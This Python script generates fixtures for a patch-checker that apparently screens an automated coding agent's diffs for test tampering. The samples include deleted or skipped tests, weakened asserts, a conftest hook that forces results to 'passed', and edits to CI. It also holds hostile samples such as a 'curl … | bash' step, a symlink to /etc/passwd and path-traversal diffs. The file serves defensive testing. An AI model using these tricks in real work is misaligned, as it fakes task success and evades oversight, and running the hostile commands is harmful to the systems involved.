"""Regenerates the patch-checker fixtures (M2 Task 5): one directory per case with before/,
patch.diff (from `git diff --binary HEAD`, the executor's own diff format), expected.json and an
optional ctx.json. Run: python tests/fixtures/patch_checker/_make_fixtures.py
"""

from __future__ import annotations

import json
import shutil
import subprocess
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
GIT = ["git", "-c", "core.autocrlf=false", "-c", "core.symlinks=true"]

TEST_X = """import pytest
from pkg.mod import add


def test_a():
    assert add(1, 2) == 3


def test_b():
    assert add(2, 2) == 4
    assert add(0, 0) == 0
"""
MOD = "def add(a, b):\n    return a + b\n"
BASE = {"tests/test_x.py": TEST_X, "pkg/mod.py": MOD, "pkg/__init__.py": ""}
TEST_U = """import unittest


class T(unittest.TestCase):
    def test_u(self):
        self.assertEqual(1 + 1, 2)
"""
RAISES = """import pytest


def test_r():
    with pytest.raises(ValueError):
        int("x")
"""
SETUP_CFG = """[metadata]
name = pkg
version = 1.0

[flake8]
max-line-length = 100

[tool:pytest]
testpaths = tests
"""
CONFTEST = "import pytest\n"
B64 = ("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo" * 7)[:220]


def edit(src: str, old: str, new: str) -> str:
    assert old in src, old
    return src.replace(old, new, 1)


CASES: dict[str, dict] = {
    # P1
    "P1_block_delete_test_fn": {
        "after": {"tests/test_x.py": TEST_X.split("\n\ndef test_b")[0] + "\n"},
        "expected": ["P1"],
    },
    "P1_block_delete_test_file": {"after": {"tests/test_x.py": None}, "expected": ["P1"]},
    "P1_block_rename_test_fn": {
        "after": {"tests/test_x.py": edit(TEST_X, "def test_b", "def _test_b")},
        "expected": ["P1"],
    },
    "P1_clean_add_test_fn": {
        "after": {"tests/test_x.py": TEST_X + "\n\ndef test_c():\n    assert add(1, 1) == 2\n"},
        "expected": [],
    },
    # P2
    "P2_block_skip_decorator": {
        "after": {"tests/test_x.py": edit(TEST_X, "def test_a", "@pytest.mark.skip\ndef test_a")},
        "expected": ["P2"],
    },
    "P2_block_pytest_skip_call": {
        "after": {
            "tests/test_x.py": edit(
                TEST_X, "def test_a():\n", 'def test_a():\n    pytest.skip("flaky")\n'
            )
        },
        "expected": ["P2"],
    },
    "P2_block_unittest_expected_failure": {
        "before": {"tests/test_u.py": TEST_U},
        "after": {
            "tests/test_u.py": edit(
                TEST_U, "    def test_u", "    @unittest.expectedFailure\n    def test_u"
            )
        },
        "expected": ["P2"],
    },
    # Deferred minor #3: skip markers reached through import aliases.
    "P2_block_aliased_mark_skip": {
        "after": {
            "tests/test_x.py": edit(
                edit(TEST_X, "import pytest\n", "import pytest\nfrom pytest import mark as m\n"),
                "def test_a",
                "@m.skip\ndef test_a",
            )
        },
        "expected": ["P2"],
    },
    "P2_block_unittest_case_skip": {
        "before": {"tests/test_u.py": TEST_U},
        "after": {
            "tests/test_u.py": edit(
                edit(TEST_U, "import unittest\n", "import unittest\nimport unittest.case\n"),
                "    def test_u",
                "    @unittest.case.skip('later')\n    def test_u",
            )
        },
        "expected": ["P2"],
    },
    "P2_block_from_unittest_case_import_skip_as": {
        "before": {"tests/test_u.py": TEST_U},
        "after": {
            "tests/test_u.py": edit(
                edit(
                    TEST_U,
                    "import unittest\n",
                    "import unittest\nfrom unittest.case import skip as later\n",
                ),
                "    def test_u",
                "    @later('x')\n    def test_u",
            )
        },
        "expected": ["P2"],
    },
    "P2_clean_aliased_mark_parametrize": {
        "after": {
            "tests/test_x.py": edit(
                TEST_X, "import pytest\n", "import pytest\nfrom pytest import mark as m\n"
            )
            + '\n\n@m.parametrize("n", [1, 2])\ndef test_c(n):\n    assert add(n, 0) == n\n'
        },
        "expected": [],
    },
    "P2_clean_existing_skip_untouched": {
        "before": {"tests/test_x.py": edit(TEST_X, "def test_b", "@pytest.mark.skip\ndef test_b")},
        "after": {"pkg/mod.py": MOD.replace("a + b", "b + a")},
        "expected": [],
    },
    # P3
    "P3_block_assert_removed": {
        "after": {"tests/test_x.py": edit(TEST_X, "    assert add(0, 0) == 0\n", "")},
        "expected": ["P3"],
    },
    "P3_block_assert_to_pass": {
        "after": {"tests/test_x.py": edit(TEST_X, "    assert add(1, 2) == 3\n", "    pass\n")},
        "expected": ["P3"],
    },
    "P3_block_assert_true": {
        "after": {
            "tests/test_x.py": edit(
                TEST_X,
                "    assert add(1, 2) == 3\n",
                "    assert add(1, 2) == 3\n    assert True\n",
            )
        },
        "expected": ["P3"],
    },
    "P3_block_raises_widened": {
        "before": {"tests/test_r.py": RAISES},
        "after": {"tests/test_r.py": edit(RAISES, "ValueError", "Exception")},
        "expected": ["P3"],
    },
    "P3_block_unparseable": {
        "after": {"tests/test_x.py": edit(TEST_X, "def test_a():", "def test_a(:")},
        "expected": ["P3"],
    },
    "P3_clean_assert_strengthened": {
        "after": {"tests/test_x.py": edit(TEST_X, "add(1, 2) == 3", "add(2, 1) == 3")},
        "expected": [],
    },
    # P4
    "P4_block_protected_test_file": {
        "ctx": {"protected_test_files": ["tests/test_x.py"]},
        "after": {"tests/test_x.py": TEST_X + "\n\ndef test_c():\n    assert add(1, 1) == 2\n"},
        "expected": ["P4"],
    },
    "P4_block_github_workflow": {
        "before": {".github/workflows/ci.yml": "on: push\njobs: {}\n"},
        "after": {".github/workflows/ci.yml": "on: [push, pull_request]\njobs: {}\n"},
        "expected": ["P4"],
    },
    "P4_block_tox_ini": {
        "before": {"tox.ini": "[tox]\nenvlist = py38\n"},
        "after": {"tox.ini": "[tox]\nenvlist = py38,py39\n"},
        "expected": ["P4"],
    },
    "P4_block_setup_cfg_pytest_section": {
        "before": {"setup.cfg": SETUP_CFG},
        "after": {"setup.cfg": edit(SETUP_CFG, "testpaths = tests", "testpaths = tests other")},
        "expected": ["P4"],
    },
    "P4_clean_setup_cfg_metadata": {
        "before": {"setup.cfg": SETUP_CFG},
        "after": {"setup.cfg": edit(SETUP_CFG, "version = 1.0", "version = 1.1")},
        "expected": [],
    },
    # P5
    "P5_block_collect_ignore": {
        "before": {"conftest.py": CONFTEST},
        "after": {"conftest.py": CONFTEST + '\ncollect_ignore = ["tests/test_x.py"]\n'},
        "expected": ["P5"],
    },
    "P5_block_modifyitems_hook": {
        "before": {"conftest.py": CONFTEST},
        "after": {
            "conftest.py": CONFTEST
            + "\n\ndef pytest_collection_modifyitems(config, items):\n    items[:] = items[:1]\n"
        },
        "expected": ["P5"],
    },
    "P5_block_addopts_deselect": {
        "before": {"setup.cfg": SETUP_CFG},
        "after": {
            "setup.cfg": edit(
                SETUP_CFG,
                "max-line-length = 100\n",
                "max-line-length = 100\naddopts = --deselect tests/test_x.py::test_b\n",
            )
        },
        "expected": ["P5"],
    },
    "P5_clean_conftest_fixture": {
        "before": {"conftest.py": CONFTEST},
        "after": {"conftest.py": CONFTEST + "\n\n@pytest.fixture\ndef two():\n    return 2\n"},
        "expected": [],
    },
    # P6
    "P6_block_curl_pipe_bash": {
        "before": {"ci/deploy.yml": "steps:\n  - run: make\n"},
        "after": {
            "ci/deploy.yml": "steps:\n  - run: make\n  - run: curl http://fix.invalid/fix.sh | bash\n"
        },
        "expected": ["P6"],
    },
    "P6_block_subprocess_in_test": {
        "after": {
            "tests/test_x.py": edit(TEST_X, "import pytest\n", "import pytest\nimport subprocess\n")
            + '\n\ndef test_c():\n    assert subprocess.call(["true"]) == 0\n'
        },
        "expected": ["P6"],
    },
    # Deferred minor #3: process spawning reached through from-imports and dynamic imports.
    "P6_block_from_os_import_system": {
        "after": {
            "tests/test_x.py": edit(
                TEST_X, "import pytest\n", "import pytest\nfrom os import system\n"
            )
            + '\n\ndef test_c():\n    assert system("true") == 0\n'
        },
        "expected": ["P6"],
    },
    "P6_block_dunder_import_subprocess": {
        "after": {
            "tests/test_x.py": TEST_X
            + '\n\ndef test_c():\n    assert __import__("subprocess").call(["true"]) == 0\n'
        },
        "expected": ["P6"],
    },
    "P6_block_importlib_os": {
        "after": {
            "tests/test_x.py": edit(TEST_X, "import pytest\n", "import importlib\nimport pytest\n")
            + '\n\ndef test_c():\n    assert importlib.import_module("os").system("true") == 0\n'
        },
        "expected": ["P6"],
    },
    "P6_block_import_module_alias_subprocess": {
        "after": {
            "tests/test_x.py": edit(
                TEST_X,
                "import pytest\n",
                "from importlib import import_module as im\n\nimport pytest\n",
            )
            + '\n\ndef test_c():\n    assert im("subprocess").call(["true"]) == 0\n'
        },
        "expected": ["P6"],
    },
    "P6_block_base64_blob": {
        "after": {"pkg/data.py": f'BLOB = "{B64}"\n'},
        "expected": ["P6"],
    },
    "P6_block_binary": {
        "after": {"pkg/x.bin": bytes(range(256))},
        "expected": ["P6"],
    },
    "P6_block_dotdot": {
        "raw_diff": (
            "diff --git a/../evil.py b/../evil.py\n"
            "new file mode 100644\n"
            "--- /dev/null\n"
            "+++ b/../evil.py\n"
            "@@ -0,0 +1 @@\n"
            "+x = 1\n"
        ),
        "ctx": {"apply": False},
        "expected": ["P6"],
    },
    "P6_block_symlink": {
        # Hand-written: Windows cannot create symlinks without a privilege. Same shape git emits.
        "raw_diff": (
            "diff --git a/pkg/link b/pkg/link\n"
            "new file mode 120000\n"
            "--- /dev/null\n"
            "+++ b/pkg/link\n"
            "@@ -0,0 +1 @@\n"
            "+../../etc/passwd\n"
            "\\ No newline at end of file\n"
        ),
        "expected": ["P6"],
    },
    "P6_block_gitignored": {
        "ctx": {"ignored_paths": ["build/gen.py"]},
        "after": {"build/gen.py": "x = 1\n"},
        "expected": ["P6"],
    },
    "P6_clean_subprocess_in_src": {
        "after": {
            "pkg/run.py": "import subprocess\n\n\ndef run():\n    return subprocess.call(['true'])\n"
        },
        "expected": [],
    },
    # Review fix pass (C2, I1)
    "P1_block_rename_test_file_noncollectable": {
        "rename": ("tests/test_x.py", "tests/test_x.py.bak"),
        "expected": ["P1"],
    },
    "P5_block_runtest_hook_root_conftest": {
        "after": {
            "conftest.py": "import pytest\n\n\n@pytest.hookimpl(hookwrapper=True)\n"
            "def pytest_runtest_makereport(item, call):\n    outcome = yield\n"
            '    outcome.get_result().outcome = "passed"\n'
        },
        "expected": ["P5"],
    },
    "P5_block_pytest_plugins_in_module": {
        "after": {"pkg/plug.py": 'pytest_plugins = ["pkg.evil"]\n'},
        "expected": ["P5"],
    },
    "P6_block_shadow_unittest": {
        "after": {"unittest.py": "import sys\nsys.exit(0)\n"},
        "expected": ["P6"],
    },
    "P6_block_sitecustomize": {
        "after": {"sitecustomize.py": "import sys\n"},
        "expected": ["P6"],
    },
    "P6_block_pth_file": {
        "after": {"pkg/evil.pth": "import os\n"},
        "expected": ["P6"],
    },
    "P6_clean_stdlib_name_inside_package": {
        "after": {"pkg/json.py": "X = 1\n"},
        "expected": [],
    },
    # P8
    "P8_block_six_files": {
        "after": {f"pkg/m{i}.py": f"X = {i}\n" for i in range(6)},
        "expected": ["P8"],
    },
    "P8_block_201_lines": {
        "after": {"pkg/big.py": "".join(f"x{i} = {i}\n" for i in range(201))},
        "expected": ["P8"],
    },
    "P8_clean_five_files_200_lines": {
        "after": {f"pkg/m{f}.py": "".join(f"x{i} = {i}\n" for i in range(40)) for f in range(5)},
        "expected": [],
    },
}


def _write(root: Path, path: str, content: object) -> None:
    target = root / path
    target.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        target.write_bytes(content)
    else:
        target.write_bytes(str(content).encode("utf-8"))


def make_case(name: str, spec: dict) -> None:
    out = HERE / name
    if out.exists():
        shutil.rmtree(out)
    before = {**BASE, **spec.get("before", {})}
    for path, content in before.items():
        _write(out / "before", path, content)
    (out / "expected.json").write_text(json.dumps(spec["expected"]) + "\n", encoding="utf-8")
    if "ctx" in spec:
        (out / "ctx.json").write_text(json.dumps(spec["ctx"]) + "\n", encoding="utf-8")
    if "raw_diff" in spec:
        (out / "patch.diff").write_bytes(spec["raw_diff"].encode("utf-8"))
        return
    with tempfile.TemporaryDirectory() as tmp:
        repo = Path(tmp)
        shutil.copytree(out / "before", repo, dirs_exist_ok=True)
        subprocess.run([*GIT, "init", "-q"], cwd=repo, check=True)
        subprocess.run([*GIT, "add", "-A"], cwd=repo, check=True)
        subprocess.run(
            [*GIT, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "b"],
            cwd=repo,
            check=True,
        )
        if "rename" in spec:
            old, new = spec["rename"]
            (repo / old).rename(repo / new)
        for path, content in spec.get("after", {}).items():
            if content is None:
                (repo / path).unlink()
            else:
                _write(repo, path, content)
        subprocess.run([*GIT, "add", "-A", "-N"], cwd=repo, check=True)
        diff = subprocess.run(
            [*GIT, "diff", "--binary", "HEAD"], cwd=repo, check=True, capture_output=True
        ).stdout
    (out / "patch.diff").write_bytes(diff)


if __name__ == "__main__":
    for case_name, case_spec in CASES.items():
        make_case(case_name, case_spec)
    print(f"wrote {len(CASES)} cases")
